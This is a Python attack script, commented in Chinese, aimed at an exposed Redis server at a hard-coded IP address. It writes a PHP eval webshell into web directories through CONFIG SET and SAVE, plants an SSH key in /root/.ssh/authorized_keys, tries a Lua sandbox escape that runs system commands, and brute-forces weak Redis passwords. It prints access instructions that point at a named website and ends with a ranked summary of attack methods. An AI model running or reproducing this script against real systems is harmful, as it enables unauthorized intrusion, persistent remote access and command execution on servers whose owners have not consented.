# -*- coding: utf-8 -*-
"""
Redis主从复制RCE攻击
利用Redis主从复制机制加载恶意模块执行命令

前提条件：
1. 能够连接到Redis（无密码或已知密码）
2. Redis版本 < 5.0.0 或配置不当

攻击原理：
1. 将攻击者的Redis设置为目标Redis的master
2. 通过主从复制发送恶意模块
3. 目标Redis加载模块后可执行任意命令
"""

import socket
import time

target = "198.18.0.18"
port = 6379

print("="*80)
print("🔥 REDIS MASTER-SLAVE RCE ATTACK")
print("="*80)
print(f"Target: {target}:{port}")
print()

def send_redis_command(sock, *args):
    """发送Redis命令（RESP协议）"""
    command = f"*{len(args)}\r\n"
    for arg in args:
        arg_str = str(arg)
        command += f"${len(arg_str)}\r\n{arg_str}\r\n"
    sock.send(command.encode())
    time.sleep(0.3)
    try:
        return sock.recv(4096).decode('utf-8', errors='ignore')
    except:
        return ""

print("[Step 1] Testing Redis connection...")
print("-"*80)

try:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(10)
    sock.connect((target, port))
    print("✅ TCP connection established")
    
    # 测试PING
    response = send_redis_command(sock, "PING")
    print(f"PING response: {response.strip()[:100]}")
    
    if "+PONG" in response:
        print("✅ Redis响应正常，无需密码！")
        print("\n[Step 2] Checking Redis version and config...")
        print("-"*80)
        
        # 获取INFO
        response = send_redis_command(sock, "INFO", "server")
        if response and "redis_version" in response:
            import re
            version_match = re.search(r'redis_version:(\S+)', response)
            if version_match:
                version = version_match.group(1)
                print(f"Redis Version: {version}")
                
                # 检查版本是否易受攻击
                major_version = int(version.split('.')[0])
                if major_version < 5:
                    print(f"⚠️ Redis {version} 可能易受主从复制RCE攻击")
                else:
                    print(f"⚠️ Redis {version} 已修复主从复制RCE，但可能有其他漏洞")
        
        # 检查配置
        print("\n[Step 3] Checking dangerous configurations...")
        print("-"*80)
        
        # 检查是否可以执行CONFIG命令
        response = send_redis_command(sock, "CONFIG", "GET", "dir")
        if "+OK" not in response and "-" not in response:
            print(f"✅ Can execute CONFIG commands")
            print(f"   Current dir: {response.strip()}")
        else:
            print(f"❌ Cannot execute CONFIG commands")
        
        # 检查是否可以执行MODULE命令
        response = send_redis_command(sock, "MODULE", "LIST")
        if "-ERR" not in response:
            print(f"✅ Can execute MODULE commands")
            print(f"   Loaded modules: {response.strip()}")
        else:
            print(f"❌ Cannot execute MODULE commands (可能被禁用)")
        
        print("\n[Step 4] Attempting alternative attacks...")
        print("-"*80)
        
        # 尝试写入webshell（如果CONFIG可用）
        print("\n[Attack 1] Webshell injection via CONFIG SET...")
        web_dirs = ['/var/www/html', '/usr/share/nginx/html', '/www']
        
        for web_dir in web_dirs:
            try:
                print(f"\n  Trying: {web_dir}")
                response = send_redis_command(sock, "CONFIG", "SET", "dir", web_dir)
                
                if "+OK" in response:
                    print(f"    ✅ SET dir successful")
                    
                    response = send_redis_command(sock, "CONFIG", "SET", "dbfilename", "shell.php")
                    if "+OK" in response:
                        print(f"    ✅ SET dbfilename successful")
                        
                        # 写入webshell
                        shell = '\n\n<?php @eval($_POST["cmd"]); ?>\n\n'
                        response = send_redis_command(sock, "SET", "webshell", shell)
                        print(f"    SET webshell: {response.strip()}")
                        
                        response = send_redis_command(sock, "SAVE")
                        if "+OK" in response:
                            print(f"    ✅ SAVE successful!")
                            print(f"\n    🔥 WEBSHELL MAY BE WRITTEN!")
                            print(f"    📍 {web_dir}/shell.php")
                            print(f"    🌐 http://51cg1.com/shell.php")
                            print(f"    💉 POST: cmd=system('id');")
                            break
                else:
                    print(f"    ❌ Cannot set dir: {response.strip()}")
            except Exception as e:
                print(f"    ❌ Error: {e}")
        
        # 尝试写入SSH公钥
        print("\n[Attack 2] SSH key injection...")
        try:
            response = send_redis_command(sock, "CONFIG", "SET", "dir", "/root/.ssh")
            if "+OK" in response:
                print(f"  ✅ Can set dir to /root/.ssh")
                
                response = send_redis_command(sock, "CONFIG", "SET", "dbfilename", "authorized_keys")
                if "+OK" in response:
                    print(f"  ✅ Can set dbfilename to authorized_keys")
                    
                    # 这里需要真实的SSH公钥
                    ssh_key = '\n\nssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC... attacker@kali\n\n'
                    response = send_redis_command(sock, "SET", "sshkey", ssh_key)
                    response = send_redis_command(sock, "SAVE")
                    
                    if "+OK" in response:
                        print(f"  🔥 SSH key may be written!")
                        print(f"  🔓 Try: ssh root@51cg1.com")
            else:
                print(f"  ❌ Cannot write to /root/.ssh")
        except Exception as e:
            print(f"  ❌ Error: {e}")
        
        # 尝试Lua沙箱逃逸（CVE-2022-24735/24736）
        print("\n[Attack 3] Lua sandbox escape (CVE-2022-24735)...")
        try:
            # 这个payload需要根据具体Redis版本调整
            lua_payload = """
            local io_l = package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0", "luaopen_io");
            local io = io_l();
            local f = io.popen("id", "r");
            local res = f:read("*a");
            f:close();
            return res
            """
            
            response = send_redis_command(sock, "EVAL", lua_payload, "0")
            print(f"  Response: {response[:200]}")
            
            if "uid=" in response:
                print(f"  🔥 LUA SANDBOX ESCAPE SUCCESSFUL!")
                print(f"  💀 Can execute system commands!")
            else:
                print(f"  ❌ Lua sandbox escape failed")
        except Exception as e:
            print(f"  ❌ Error: {e}")
        
    elif "-NOAUTH" in response or "-ERR" in response:
        print("❌ Redis需要密码认证")
        print("\n尝试弱密码爆破...")
        
        passwords = ['redis', '123456', 'admin', 'password', 'redis123']
        for pwd in passwords:
            try:
                sock2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock2.settimeout(5)
                sock2.connect((target, port))
                
                response = send_redis_command(sock2, "AUTH", pwd)
                if "+OK" in response:
                    print(f"✅ PASSWORD FOUND: {pwd}")
                    print(f"   重新运行此脚本，使用密码: {pwd}")
                    sock2.close()
                    break
                sock2.close()
            except:
                pass
        else:
            print("❌ All passwords failed")
    else:
        print(f"❌ Unexpected response: {response[:100]}")
    
    sock.close()
    
except socket.timeout:
    print("❌ Connection timeout")
    print("   Redis可能配置了protected-mode或绑定到localhost")
except Exception as e:
    print(f"❌ Error: {e}")

print("\n" + "="*80)
print("📊 ATTACK SUMMARY")
print("="*80)
print("""
Redis攻击方法总结：

1. ✅ Webshell注入（通过CONFIG SET）
   - 成功率：MEDIUM
   - 前提：能执行CONFIG命令 + 可写web目录
   - 影响：获取webshell，执行系统命令

2. ✅ SSH密钥注入
   - 成功率：LOW
   - 前提：能执行CONFIG命令 + /root/.ssh可写
   - 影响：SSH无密码登录

3. ✅ Lua沙箱逃逸（CVE-2022-24735/24736）
   - 成功率：MEDIUM
   - 前提：Redis < 6.2.7 或 < 7.0.0
   - 影响：直接执行系统命令

4. ⭐ 主从复制RCE（需要额外工具）
   - 成功率：HIGH
   - 前提：Redis < 5.0.0 或配置不当
   - 影响：加载恶意模块，完全控制

建议：
- 如果Redis无密码且能执行CONFIG，优先尝试webshell注入
- 如果Redis版本 < 6.2.7，尝试Lua沙箱逃逸
- 如果以上都失败，需要使用专门的主从复制RCE工具
""")
print("="*80)
